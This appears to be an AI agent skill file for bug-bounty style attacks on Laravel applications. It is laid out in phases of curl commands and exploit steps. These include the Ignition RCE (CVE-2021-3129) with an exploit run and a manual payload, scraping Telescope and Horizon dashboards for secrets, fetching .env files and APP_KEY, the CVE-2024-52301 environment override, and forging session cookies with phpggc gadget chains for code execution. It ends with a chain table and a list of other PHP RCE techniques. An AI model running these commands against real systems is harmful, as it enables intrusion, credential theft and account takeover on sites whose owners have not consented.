---
name: hunt-laravel
description: Hunt Laravel specific vulnerabilities — Debug mode leakage (APP_DEBUG=true exposes full stack trace + env vars), Laravel Telescope/Horizon dashboard unauthorized access, Ignition RCE (CVE-2021-3129), Signed URL manipulation, Queue Worker abuse, mass assignment via Eloquent, deserialization via cookies, .env file exposure. Use when target runs Laravel (PHP) — detected via X-Powered-By, Laravel session cookies, or /storage/ paths.
sources: cve_database, laravel_security_advisories
report_count: 0
---

# HUNT-LARAVEL — Laravel Specific Vulnerabilities

## Crown Jewel Targets

Laravel debug mode enabled in production = instant RCE via Ignition (CVE-2021-3129).

**Highest-value findings:**
- **Ignition RCE (CVE-2021-3129)** — `APP_DEBUG=true` + Laravel < 8.4.2 → `/_ignition/execute-solution` RCE without auth
- **Telescope dashboard** — `/telescope` exposes full request/response logs, DB queries, Redis commands, scheduled jobs, environment variables
- **Horizon dashboard** — `/horizon` exposes queue job details, failed jobs with full payloads (may contain API keys, PII)
- **Signed URL manipulation** — if `URL::signedRoute` validates wrong params → bypass signed URL → unauthorized actions
- **.env exposure** — `APP_KEY` leaked → decrypt all encrypted cookies → forge session → ATO

---

## Phase 1 — Fingerprint Laravel

```bash
# Laravel-specific indicators
curl -sI https://$TARGET/ | grep -i "laravel_session\|x-powered-by.*php"
curl -s https://$TARGET/ | grep -i "laravel\|Illuminate\|csrf-token"

# Common Laravel paths
for path in /storage /public /resources "/vendor/laravel" "/.env" "/artisan"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  [ "$STATUS" != "404" ] && echo "$path: $STATUS"
done

# Check error page (trigger 404)
curl -s "https://$TARGET/definitely-does-not-exist-xyz" | grep -i "laravel\|Whoops\|Ignition\|symfony"
```

---

## Phase 2 — Debug Mode & Ignition RCE (CVE-2021-3129)

```bash
# Step 1: Check if debug mode is enabled (Whoops error page)
curl -s "https://$TARGET/nonexistent" | grep -i "Whoops\|APP_DEBUG\|Ignition"

# If Whoops/Ignition is visible → debug mode ON → test CVE-2021-3129

# Step 2: Check Ignition endpoint
curl -s "https://$TARGET/_ignition/health-check" | head -5

# Step 3: CVE-2021-3129 — Laravel < 8.4.2 RCE via log file manipulation
# (Requires debug mode + writable storage/logs)
# Tool: ambionics/laravel-ignition-rce
git clone https://github.com/ambionics/laravel-ignition-rce /tmp/laravel-rce
php /tmp/laravel-rce/exploit.php https://$TARGET "id"

# Manual test — send solution request
curl -s -X POST "https://$TARGET/_ignition/execute-solution" \
  -H "Content-Type: application/json" \
  -d '{
    "solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
    "parameters": {
      "variableName": "x",
      "viewFile": "php://filter/write=convert.base64-decode/resource=../storage/logs/laravel.log"
    }
  }'
```

---

## Phase 3 — Laravel Telescope & Horizon

```bash
# Telescope — request/response logs, DB queries, jobs, cache, events
curl -s "https://$TARGET/telescope" | grep -i "telescope\|laravel"
curl -s "https://$TARGET/telescope/api/requests" | python3 -m json.tool 2>/dev/null | head -50
curl -s "https://$TARGET/telescope/api/commands" | python3 -m json.tool 2>/dev/null | head -30
curl -s "https://$TARGET/telescope/api/redis" | python3 -m json.tool 2>/dev/null | head -30
curl -s "https://$TARGET/telescope/api/environment" | python3 -m json.tool 2>/dev/null | head -50

# Horizon — queue worker dashboard
curl -s "https://$TARGET/horizon" | grep -i "horizon\|laravel"
curl -s "https://$TARGET/horizon/api/stats" | python3 -m json.tool 2>/dev/null
curl -s "https://$TARGET/horizon/api/jobs/failed" | python3 -m json.tool 2>/dev/null | head -50
# Failed job payloads often contain full request data including auth tokens

# Common paths
for path in /telescope /telescope/requests /telescope/api /horizon /horizon/api/stats; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  [ "$STATUS" = "200" ] && echo "[+] ACCESSIBLE: $TARGET$path"
done
```

---

## Phase 4 — .env File & APP_KEY Exposure

```bash
# Direct .env access
curl -s "https://$TARGET/.env" | grep -i "APP_KEY\|DB_PASSWORD\|SECRET\|KEY"
curl -s "https://$TARGET/.env.production"
curl -s "https://$TARGET/.env.backup"
curl -s "https://$TARGET/.env.local"

# If APP_KEY found:
APP_KEY="base64:XXXXXXX"
echo "APP_KEY=$APP_KEY"
# → Can decrypt all Laravel encrypted cookies
# → Can forge session cookies → ATO for any user

# Also check
curl -s "https://$TARGET/storage/logs/laravel.log" | tail -100 | grep -i "exception\|error\|key\|password"
```

---

## Phase 4b — Environment override via query args (CVE-2024-52301)
When `register_argc_argv=On` (php.ini), Laravel parses the query-string as CLI args, so `?--env=` overrides `APP_ENV` over HTTP -> flip the app into `local`/`testing` config (debug on, seeded creds, weaker guards).
```bash
curl -s "https://$TARGET/?--env=local"          # force debug/local config
curl -s "https://$TARGET/login?--env=testing"    # swap to testing DB/config
# Confirm: debug/Whoops page or a different env banner. Fixed 11.31.0 / 10.48.23 / 9.52.17.
```

## Phase 5 — Signed URL Manipulation

```bash
# Laravel signed URLs contain signature param: ?signature=HASH
# Find signed URL endpoints
cat recon/$TARGET/urls.txt | grep "signature="

# Test: modify a non-signature parameter — should fail validation
SIGNED_URL="https://$TARGET/unsubscribe?user=123&email=test@test.com&signature=VALID_SIG"

# Modify user ID → should fail if properly signed
curl -s "${SIGNED_URL/user=123/user=999}"

# Test signature bypass: remove signature entirely
curl -s "${SIGNED_URL/&signature=VALID_SIG/}"

# Test: does the app validate ALL parameters or just some?
curl -s "${SIGNED_URL}&extra=malicious"
```

---

## Phase 6 — Mass Assignment via Eloquent

Laravel-specific sink: a model with `protected $guarded = []` (or over-broad `$fillable`) lets any JSON field reach the column. Send `is_admin`/`role`/`verified`/`email_verified_at` on `create`/`update`/`register` endpoints. Full mass-assignment payload matrix and detection → **`hunt-api-misconfig`**.

---

## Phase 7 — Laravel Cookie Deserialization

Laravel decrypts the `laravel_session`/XSRF cookie with `APP_KEY`, then `unserialize()`s it. A leaked `APP_KEY` (Phase 4) → forge a cookie carrying a phpggc Laravel gadget chain → RCE. PHP gadget-chain mechanics / phpggc usage → **`hunt-deserialization`**.

```bash
# If APP_KEY is known, forge a session cookie with malicious serialized payload
# Uses phpggc gadget chains

# Get the app key
APP_KEY=$(curl -s "https://$TARGET/.env" | grep "^APP_KEY=" | cut -d= -f2)

# Generate payload with phpggc
php phpggc Laravel/RCE5 system 'id' | base64

# Sign the cookie with the app key using laravel-cookie-forge script
# python3 laravel_cookie_forge.py --key "$APP_KEY" --payload "PHPGGC_PAYLOAD"
```

---

## Chain Table

| Laravel finding | Chain to | Impact |
|----------------|----------|--------|
| Debug mode ON | CVE-2021-3129 Ignition RCE | Critical RCE |
| Telescope accessible | Read API keys, DB queries, env vars | High - credential theft |
| Horizon accessible | Read failed job payloads | High - PII/token exfil |
| .env exposed with APP_KEY | Forge session cookie → ATO | Critical ATO |
| Signed URL bypass | Unauthorized actions (unsubscribe any user, etc.) | Medium-High |
| Mass assignment | Set is_admin=true → privilege escalation | Critical |

---

## Validation

✅ Ignition RCE: `id` command output returned in response
✅ Telescope: API responses contain DB queries with credentials or user tokens
✅ APP_KEY: Forged session cookie accepted, returns another user's profile
✅ Mass assignment: `is_admin: true` accepted, account now has admin privileges

**Severity:**
- Ignition RCE: Critical
- Telescope/Horizon with sensitive data: High
- .env with APP_KEY: Critical
- Mass assignment to admin: Critical

---

## Related Skills & Chains

- **`hunt-rce`** — Ignition (CVE-2021-3129) and APP_KEY→cookie-forge are the two Laravel RCE paths; route gadget/exploit mechanics here.
- **`hunt-deserialization`** — PHP phpggc gadget chains for the forged-cookie path once `APP_KEY` leaks.
- **`hunt-api-misconfig`** — Eloquent mass-assignment payload matrix (`is_admin`/`role`/`verified`).
- **`hunt-source-leak`** — `.env`, `storage/logs/laravel.log`, and GitHub leaks of `APP_KEY`/DB creds.
- **`hunt-ssrf`** — Telescope/Horizon-disclosed internal endpoints as SSRF pivot targets.

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### CVE-2024-4577: PHP-CGI Argument Injection (2024)
- **What:** PHP-CGI argument injection on Windows via Best-Fit character mapping bypasses CVE-2012-1823 fix
- **When to use:** any PHP app running on Windows with PHP-CGI (XAMPP, IIS+PHP-CGI)
- **Key insight:** Windows Best-Fit mapping converts soft-hyphen (0xAD) to real hyphen (0x2D), allowing `-d` flag injection; `php-cgi` with `-d allow_url_include=1 -d auto_prepend_file=php://input` → RCE via POST body
- URL: https://blog.orange.tw/posts/2024-06-cve-2024-4577-yet-another-php-rce/

### How an Obscure PHP Footgun Led to RCE in Craft CMS (2024)
- **What:** PHP `register_argc_argv` quirk feeds query string into CLI-style argument parsing in web context
- **When to use:** Craft CMS or any PHP app that parses `$_SERVER['argv']` or uses `register_argc_argv`
- **Key insight:** query string populates `$_SERVER['argv']` when `register_argc_argv=On` — inject CLI flags via URL query to override configs, enable debug, or inject commands
- URL: https://www.assetnote.io/resources/research/how-an-obscure-php-footgun-led-to-rce-in-craft-cms

### PHP Development Server Source Disclosure (2023)
- **What:** PHP built-in dev server leaks raw `.php` source code instead of executing it
- **When to use:** target appears to run PHP dev server (staging/test instances, detect via headers or unusual 404)
- **Key insight:** specific HTTP methods or path tricks cause the dev server to serve raw PHP source including credentials, API keys, `APP_KEY`; commonly left on forgotten staging instances
- URL: https://blog.projectdiscovery.io/php-http-server-source-disclosure/

### Persistent PHP Payloads in PNGs (2022)
- **What:** inject PHP code into PNG image chunks that survives GD library processing
- **When to use:** Laravel/PHP apps with image upload + GD/ImageMagick resize/conversion
- **Key insight:** place PHP code in PNG PLTE/tEXt/zTXt chunks that GD preserves; if stored with `.php` extension or included via LFI, the payload executes post-processing
- URL: https://www.synacktiv.com/publications/persistent-php-payloads-in-pngs-how-to-inject-php-code-in-an-image-and-keep-it-there.html

### PHP-FPM RCE via fastcgi_split_path_info (CVE-2019-11043) (2019)
- **What:** RCE via path manipulation when nginx uses specific `fastcgi_split_path_info` regex
- **When to use:** Laravel/PHP behind nginx with `try_files` + `fastcgi_split_path_info` configuration
- **Key insight:** `%0a` newline causes regex to set `PATH_INFO` to empty → arbitrary PHP config override via `FCGI_PARAMS`; tool `phuip-fpizdam` automates; check with `/index.php/path%0ainfo`
- URL: https://blog.orange.tw/2019/10/an-analysis-and-thought-about-recently.html

### CRLF Injection Into PHP's cURL Options (2018)
- **What:** CRLF injection in cURL options for header smuggling in outbound PHP requests
- **When to use:** Laravel/PHP apps making outbound HTTP requests via Guzzle/cURL with user-controlled URLs or headers
- **Key insight:** inject `\r\n` into cURL header options to add arbitrary headers; chain with SSRF to reach internal services with forged `Authorization` headers
- URL: https://medium.com/@tomnomnom/crlf-injection-into-phps-curl-options-e2e0d7cfe545
